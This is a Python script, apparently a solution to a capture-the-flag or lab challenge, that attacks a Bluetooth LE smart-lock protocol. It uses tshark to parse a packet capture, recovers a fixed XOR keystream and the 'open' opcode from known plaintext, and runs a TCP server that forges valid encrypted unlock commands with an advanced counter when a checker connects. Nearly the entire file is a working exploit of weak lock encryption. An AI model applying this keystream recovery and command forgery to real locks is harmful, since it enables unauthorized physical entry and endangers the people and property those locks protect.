import socket
import subprocess
import sys
import zlib


def tshark_fields(pcap: str, display_filter: str, fields: list[str]) -> list[list[str]]:
    """Run tshark with a display filter and return the requested fields,
    one row (list of strings) per matching packet."""
    cmd = ["tshark", "-r", pcap, "-Y", display_filter, "-T", "fields"]
    for fld in fields:
        cmd += ["-e", fld]
    out = subprocess.run(cmd, capture_output=True, text=True, check=True).stdout
    rows = []
    for line in out.splitlines():
        line = line.strip()
        if not line:
            continue
        rows.append(line.split("\t"))
    return rows


def find_sessions(pcap: str):
    """
    Locate every lock connection in the pcap and return, for each one,
    the Access Address that identifies its packets on the link layer.
    """
    connects = tshark_fields(
        pcap, "btle.advertising_header.pdu_type == 0x05", ["frame.number"]
    )
    access_addrs = []
    for (frame_no,) in connects:
        # the Access Address used for the connection appears on the
        # packet right after the CONNECT_IND
        nxt = int(frame_no) + 1
        rows = tshark_fields(pcap, f"frame.number == {nxt}", ["btle.access_address"])
        if rows and rows[0] and rows[0][0]:
            access_addrs.append(rows[0][0])
    return access_addrs


def parse_session(pcap: str, access_addr: str):
    """
    Pull the full ATT exchange for one session and pick out, purely by
    opcode and payload length (no fixed handle numbers assumed):
      - the command counter read-back (a Read Response with a 2-byte value)
      - the cleartext challenge (a Notification with a 4-byte value)
      - the encrypted command frame (a Write Request with an 11-byte value)
      - the encrypted status frame (the Notification that follows it, 11 bytes)
    """
    rows = tshark_fields(
        pcap,
        f"btle.access_address == {access_addr} && btatt",
        ["btatt.opcode", "btatt.handle", "btatt.value"],
    )

    counter_read = challenge = cmd = status = None
    command_handle = None

    for row in rows:
        # tshark drops trailing empty fields instead of printing empty
        # strings, so a row can be shorter than the number of -e options
        row = row + [""] * (3 - len(row))
        opcode, handle, value = row[0], row[1], row[2]
        if not value:
            continue
        data = bytes.fromhex(value)
        if opcode == "0x0b" and len(data) == 2 and counter_read is None:
            counter_read = data
        elif opcode == "0x1b" and len(data) == 4 and challenge is None:
            challenge = data
        elif opcode == "0x12" and len(data) == 11 and cmd is None:
            cmd = data
            command_handle = int(handle, 16)
        elif opcode == "0x1b" and len(data) == 11 and cmd is not None and status is None:
            status = data

    if None in (counter_read, challenge, cmd, status):
        raise RuntimeError(f"incomplete session data for access address {access_addr}")

    return {
        "counter_read": counter_read,
        "challenge": challenge,
        "cmd": cmd,
        "status": status,
        "command_handle": command_handle,
    }


def xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def derive_keystream(session: dict) -> tuple[bytes, int]:
    """
    Recover the 11-byte keystream and the opcode used for "open" from a
    single parsed session, using only known-plaintext material that is
    available in the capture itself (the cleartext challenge, the read
    counter, the assumption that a successful status byte is 0x00, and
    a standard CRC-32 recomputed once opcode/counter/challenge are known).
    """
    cmd, status = session["cmd"], session["status"]
    challenge = session["challenge"]

    # counter+challenge bytes are identical in cmd and status -> position-based XOR cipher
    assert cmd[1:7] == status[1:7], "cmd/status mismatch: not a simple XOR cipher?"

    ks_challenge = xor_bytes(cmd[3:7], challenge)

    counter_used = int.from_bytes(session["counter_read"], "little") + 1
    counter_le = counter_used.to_bytes(2, "little")
    ks_counter = xor_bytes(cmd[1:3], counter_le)

    ks_byte0 = status[0] ^ 0x00  # success status assumed to be 0x00
    opcode = cmd[0] ^ ks_byte0

    plain7 = bytes([opcode]) + counter_le + challenge
    crc_le = zlib.crc32(plain7).to_bytes(4, "little")
    ks_crc = xor_bytes(cmd[7:11], crc_le)

    keystream = bytes([ks_byte0]) + ks_counter + ks_challenge + ks_crc
    assert len(keystream) == 11
    return keystream, opcode


def recover_protocol(pcap: str):
    """
    Full pipeline: find every session in the pcap, derive the keystream
    from the first one, then use the rest to confirm it (and to work out
    the highest counter value the lock has already accepted).
    """
    access_addrs = find_sessions(pcap)
    if not access_addrs:
        raise RuntimeError("no lock connections found in the capture")

    sessions = [parse_session(pcap, addr) for addr in access_addrs]

    keystream, opcode = derive_keystream(sessions[0])
    command_handle = sessions[0]["command_handle"]

    max_counter_used = 0
    for s in sessions:
        ks, _ = derive_keystream(s)
        assert ks == keystream, "keystream is not constant across sessions!"
        max_counter_used = max(max_counter_used, int.from_bytes(s["counter_read"], "little") + 1)

    return keystream, opcode, command_handle, max_counter_used


def build_frame(keystream: bytes, opcode: int, counter: int, challenge: bytes) -> bytes:
    plain = bytes([opcode]) + counter.to_bytes(2, "little") + challenge
    crc = zlib.crc32(plain)
    plain += crc.to_bytes(4, "little")
    return xor_bytes(plain, keystream)


def handle_connection(conn: socket.socket, addr, keystream: bytes, opcode: int,
                       command_handle: int, counter: int) -> bool:
    print(f"\n=== Connection from {addr} (counter={counter}) ===")
    f = conn.makefile("rw", buffering=1)

    line = f.readline().strip()
    print(f"<- {line}")
    if not line.startswith("NOTIFY"):
        print(f"unexpected line from the lock: {line!r}")
        return False

    _, _, challenge_hex = line.split()
    challenge = bytes.fromhex(challenge_hex)

    frame = build_frame(keystream, opcode, counter, challenge)
    out_line = f"WRITE 0x{command_handle:04x} {frame.hex()}"
    print(f"-> {out_line}")
    f.write(out_line + "\n")
    f.flush()

    reply = f.readline().strip()
    print(f"<- {reply}")
    if not reply.startswith("NOTIFY"):
        print("no valid status reply received.")
        return False

    _, _, status_hex = reply.split()
    plain_status = xor_bytes(bytes.fromhex(status_hex), keystream)
    ok = plain_status[0] == 0x00
    print(f"   decoded status: {plain_status.hex()} -> {'SUCCESS' if ok else 'FAIL'}")
    return ok


def main():
    pcap = sys.argv[1] if len(sys.argv) > 1 else "capture-7.pcap"
    bind_addr = sys.argv[2] if len(sys.argv) > 2 else "0.0.0.0"
    port = int(sys.argv[3]) if len(sys.argv) > 3 else 9101
    expected_connections = int(sys.argv[4]) if len(sys.argv) > 4 else 2

    print(f"Analyzing {pcap} with tshark...")
    keystream, opcode, command_handle, max_counter_used = recover_protocol(pcap)
    print(f"Recovered keystream : {keystream.hex()}")
    print(f"Recovered opcode    : {opcode:#04x}")
    print(f"Command handle      : {command_handle:#06x}")
    print(f"Highest counter seen: {max_counter_used}")

    counter = max_counter_used + 1

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((bind_addr, port))
    srv.listen(5)
    print(f"\nListening on {bind_addr}:{port} — waiting for the checker to connect...")

    results = []
    for _ in range(expected_connections):
        conn, addr = srv.accept()
        with conn:
            ok = handle_connection(conn, addr, keystream, opcode, command_handle, counter)
            results.append(ok)
        counter += 1

    print("\nResults:", ["OK" if r else "FAILED" for r in results])


if __name__ == "__main__":
    main()
